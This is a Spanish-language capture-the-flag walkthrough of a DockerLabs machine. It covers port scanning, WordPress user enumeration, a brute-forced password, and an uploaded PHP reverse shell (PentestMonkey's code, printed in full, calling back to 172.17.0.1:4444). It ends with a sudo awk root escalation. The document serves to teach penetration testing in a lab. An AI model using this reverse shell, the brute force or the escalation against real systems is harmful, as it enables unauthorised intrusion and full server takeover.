# Escolares (DockerLabs)

En esta máquina llamada Escolares de DockerLabs, hemos usado las siguientes técnicas:

- **Escaneo de puertos y servicios con Nmap**
- **Fuzzing de directorios ocultos con Gobuster**
- **Enumeración de usuarios de WordPress y ataque de fuerza bruta con WPScan**
- **Creación de diccionario personalizado con CUPP**
- **Subida y acceso de una reverse shell PHP mediante el plugin WP File Manager**
- **Escalada de privilegios mediante sudo y Awk**

## Enumeración

Empezamos la máquina con un escaneo de puertos abiertos y versiones con nmap.

```text
# Nmap 7.95 scan initiated Fri Apr 25 20:20:28 2025 as: /usr/lib/nmap/nmap -p- --open -sVC -n -Pn --min-rate 5000 -oN escaneo.txt 172.17.0.2
Nmap scan report for 172.17.0.2
Host is up (0.0000030s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 42:24:24:f5:66:68:a4:ad:8e:24:0d:70:4a:a5:e3:4f (ECDSA)
|_  256 29:42:2e:b6:85:ae:fb:09:89:8d:b9:c1:dc:4d:fc:1e (ED25519)
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-title: P\xC3\xA1gina Escolar Universitaria
|_http-server-header: Apache/2.4.58 (Ubuntu)
MAC Address: 02:42:AC:11:00:02 (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Apr 25 20:20:35 2025 -- 1 IP address (1 host up) scanned in 7.32 seconds
                       
```

Nmap nos reporta dos puertos abiertos:

22/tcp = Servicio SSH con OpenSSH 9.6p1.

80/tcp = Servicio HTTP con Apache.

### Reconocimiento web

Vamos al navegador que nos muestra lo que parece ser la web de una universidad, la parte mas interesante es el apartado de profesores que nos muestra mucha información sobre ellos nombre fecha de nacimiento email, etc..

![web1.png](images/web1.png)

![webprofes.png](images/webprofes.png)

### Fuzzing de directorios ocultos (Gobuster)

Revisamos bien todo pero no parece haber nada mas interesante asi que decidimos hacer un poco de fuzzing de directorios ocultos con gobuster.

Gobuster nos da mas pistas sobre esta web, nos muestra un directorio llamado wordpress, así que estamos ante un wordpress oculto navegamos hasta el para ver que nos muestra.

```text
gobuster dir  -w /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt -u http://172.17.0.2 -x 'txt,php,html,jpg'
```

![gobuster.png](images/gobuster.png)

Nos presenta una pagina titulada Wordpress de Administracion TLuisillo_o, ya tenemos un posible administrador llamado TLuisillo_o pero usaremos wpscan para asegurarnos e intentar sacar posibles usuarios.

![webwordpress1.png](images/webwordpress1.png)

## Explotación

### Enumeracion de usuarios con wpscan

```text
wpscan --url [http://172.17.0.2/wordpress](http://172.17.0.2/wordpress) --enumerate u 
```

![wpscan1.png](images/wpscan1.png)

Wpscan nos descubre un usuario que como ya imaginamos se trata de luisillo.

![wpscan2.png](images/wpscan2.png)

Ahora tenemos un usuario pero no disponemos de ninguna contraseña útil, probamos con rockyou pero no nos da ningun resultado asi que recordamos que en el apartado de profesores, ya nos salia Luis como administrador de Wordpress.

![profes.png](images/profes.png)

### Creación de diccionario con CUPP

La idea seria que con los datos que disponemos , crear nuestro propio diccionario para luisillo.

Usaremos CUPP para crearlo.

![cupp.png](images/cupp.png)

Una vez creado nuestro diccionario personalizado usaremos de nuevo wpscan para encontrar con fuerza bruta la contraseña de luisillo.

### Fuerza bruta con wpscan

```text
 wpscan --url http://172.17.0.2/wordpress --usernames luisillo --passwords luis.txt --force
```

![luisillopass.png](images/luisillopass.png)

Encontramos el password de luisillo:Luis1981, ya podemos ir al panel de login de wordpress, que habitualmente esta en wp-admin, para loguearnos, y acceder a wordpress.

![panelwordpres.png](images/panelwordpres.png)

![panel.png](images/panel.png)

Una vez dentro nos encontramos un plugin llamado WP File Manager que permite gestionar los archivos del servidor directamente desde el panel de administración y por tanto nos permite subir archivos.

![wpfiles.png](images/wpfiles.png)

Usaremos la PHP reverseshell de PentestMonkey que siempre funciona muy bien.

```php
<?php
// php-reverse-shell - A Reverse Shell implementation in PHP. Comments stripped to slim it down. RE: https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php
// Copyright (C) 2007 pentestmonkey@pentestmonkey.net

set_time_limit (0);
$VERSION = "1.0";
$ip = '172.17.0.1';
$port = 4444;
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; bash -i';
$daemon = 0;
$debug = 0;

if (function_exists('pcntl_fork')) {
	$pid = pcntl_fork();
	
	if ($pid == -1) {
		printit("ERROR: Can't fork");
		exit(1);
	}
	
	if ($pid) {
		exit(0);  // Parent exits
	}
	if (posix_setsid() == -1) {
		printit("Error: Can't setsid()");
		exit(1);
	}

	$daemon = 1;
} else {
	printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}

chdir("/");

umask(0);

// Open reverse connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
	printit("$errstr ($errno)");
	exit(1);
}

$descriptorspec = array(
   0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
   1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
   2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (!is_resource($process)) {
	printit("ERROR: Can't spawn shell");
	exit(1);
}

stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

printit("Successfully opened reverse shell to $ip:$port");

while (1) {
	if (feof($sock)) {
		printit("ERROR: Shell connection terminated");
		break;
	}

	if (feof($pipes[1])) {
		printit("ERROR: Shell process terminated");
		break;
	}

	$read_a = array($sock, $pipes[1], $pipes[2]);
	$num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

	if (in_array($sock, $read_a)) {
		if ($debug) printit("SOCK READ");
		$input = fread($sock, $chunk_size);
		if ($debug) printit("SOCK: $input");
		fwrite($pipes[0], $input);
	}

	if (in_array($pipes[1], $read_a)) {
		if ($debug) printit("STDOUT READ");
		$input = fread($pipes[1], $chunk_size);
		if ($debug) printit("STDOUT: $input");
		fwrite($sock, $input);
	}

	if (in_array($pipes[2], $read_a)) {
		if ($debug) printit("STDERR READ");
		$input = fread($pipes[2], $chunk_size);
		if ($debug) printit("STDERR: $input");
		fwrite($sock, $input);
	}
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

function printit ($string) {
	if (!$daemon) {
		print "$string\n";
	}
}

?>
```

![subida.png](images/subida.png)

Ponemos el servidor en escucha al puerto escogido, en nuestro caso es el 4444, y vamos al navegador a buscar el archivo reverse.php.

![reversenav.png](images/reversenav.png)

La reverseshell funciona y conseguimos acceso como www-data.

![recivenc.png](images/recivenc.png)

Nos dirigimos al directorio `/home` y encontramos un archivo llamado `secret.txt` alli encontramos otro password de luisillo, lo probamos para SSH y nos funciona.

![sshpass.png](images/sshpass.png)

![ssh.png](images/ssh.png)

## Escalada de privilegios

Para escalar privilegios usamos el omando `sudo -l` y nos reporta que podemos usar la herramienta `awk` como `root`, que sirve para buscar y modificar texto en archivos o entradas de datos en linux.

![sudol.png](images/sudol.png)

Nos vamos a gtfobins para buscar como hacerlo y solo se trata de un simple comando.

`sudo awk 'BEGIN {system("/bin/sh")}'`

Nos convertimos el root. Maquina powneada.

![root.png](images/root.png)